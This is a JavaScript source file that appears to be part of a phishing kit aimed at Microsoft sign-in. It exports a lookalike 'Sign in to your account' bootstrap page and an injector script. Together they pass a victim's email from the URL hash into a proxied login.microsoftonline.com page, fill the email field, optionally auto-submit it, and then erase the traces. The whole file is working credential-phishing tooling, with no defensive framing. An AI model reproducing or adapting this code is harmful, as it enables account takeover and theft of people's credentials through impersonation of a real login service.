/* ============================================================
   Hash-prefill: bootstrap + injector
   #victim@contoso.com    -> prefill only
   #victim@contoso.com!   -> prefill and submit

   The email is handed over two ways (query param + sessionStorage)
   so it survives the redirect even if storage is blocked in
   private mode / in-app browsers.
   ============================================================ */

export const BOOTSTRAP = `<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Sign in to your account</title>
<style>
html,body{height:100%;margin:0;background:#fff}
body{display:grid;place-items:center;font-family:"Segoe UI",Arial,sans-serif}
.s{width:26px;height:26px;border:3px solid #e3e3e3;border-top-color:#0067b8;
border-radius:50%;animation:r .8s linear infinite}
@keyframes r{to{transform:rotate(360deg)}}
</style></head><body><div class="s"></div>
<script>
(function () {
  var raw = location.hash.slice(1);
  var email = "";
  var auto = false;

  if (raw) {
    if (raw.slice(-1) === "!") { auto = true; raw = raw.slice(0, -1); }
    try { email = decodeURIComponent(raw); } catch (e) { email = raw; }
    email = email.replace(/^\\\\/+/, "").trim();
  }

  var valid = email && email.indexOf("@") > -1;

  try {
    if (valid) {
      sessionStorage.setItem("__pf", email);
      sessionStorage.setItem("__pfAuto", auto ? "1" : "0");
    } else {
      sessionStorage.removeItem("__pf");
      sessionStorage.removeItem("__pfAuto");
    }
  } catch (e) {}

  var q = "";
  if (valid) {
    q = "?__pf=" + encodeURIComponent(email) + (auto ? "&__pfAuto=1" : "");
  }

  location.replace("/__h/login.microsoftonline.com/" + q);
})();
</script></body></html>`;

export const PREFILL = `<script>
(function () {
  var RE = /^[^\\\\s@]+@[^\\\\s@]+\\\\.[^\\\\s@]{2,}$/;
  var email = "";
  var auto = false;

  try {
    var qs = new URLSearchParams(location.search);
    email = (qs.get("__pf") || "").trim();
    auto = qs.get("__pfAuto") === "1";
  } catch (e) {}

  if (!email) {
    try {
      email = (sessionStorage.getItem("__pf") || "").trim();
      auto = sessionStorage.getItem("__pfAuto") === "1";
    } catch (e) {}
  }

  if (!email || !RE.test(email)) return;

  var done = false;

  function field() {
    return document.getElementById("i0116") ||
           document.querySelector('input[name="loginfmt"]') ||
           document.querySelector('input[type="email"]');
  }

  function visible(i) {
    if (!i) return false;
    var r = i.getBoundingClientRect();
    return r.width > 0 && r.height > 0;
  }

  function fill() {
    if (done) return true;

    var i = field();
    if (!visible(i)) return false;

    i.focus();
    i.value = email;
    i.dispatchEvent(new Event("input", { bubbles: true }));
    i.dispatchEvent(new Event("change", { bubbles: true }));
    i.dispatchEvent(new KeyboardEvent("keyup", { bubbles: true, key: "a" }));

    done = true;

    try {
      sessionStorage.removeItem("__pf");
      sessionStorage.removeItem("__pfAuto");
    } catch (e) {}

    try {
      var qs = new URLSearchParams(location.search);
      if (qs.has("__pf") || qs.has("__pfAuto")) {
        qs.delete("__pf");
        qs.delete("__pfAuto");
        var s = qs.toString();
        history.replaceState(null, "", location.pathname + (s ? "?" + s : ""));
      } else if (location.hash) {
        history.replaceState(null, "", location.pathname + location.search);
      }
    } catch (e) {}

    if (auto) {
      setTimeout(function () {
        var b = document.getElementById("idSIButton9") ||
                document.getElementById("idBtn_Next") ||
                document.querySelector('input[type="submit"], button[type="submit"]');
        if (b) { b.click(); return; }
        var f = i.form;
        if (f) { f.requestSubmit ? f.requestSubmit() : f.submit(); }
      }, 400);
    }
    return true;
  }

  if (fill()) return;

  var mo = new MutationObserver(function () { if (fill()) mo.disconnect(); });
  mo.observe(document.documentElement, { childList: true, subtree: true });

  var n = 0;
  var iv = setInterval(function () {
    if (fill() || ++n > 80) { clearInterval(iv); mo.disconnect(); }
  }, 100);

  addEventListener("pagehide", function () {
    clearInterval(iv);
    mo.disconnect();
  });
})();
</script>`;
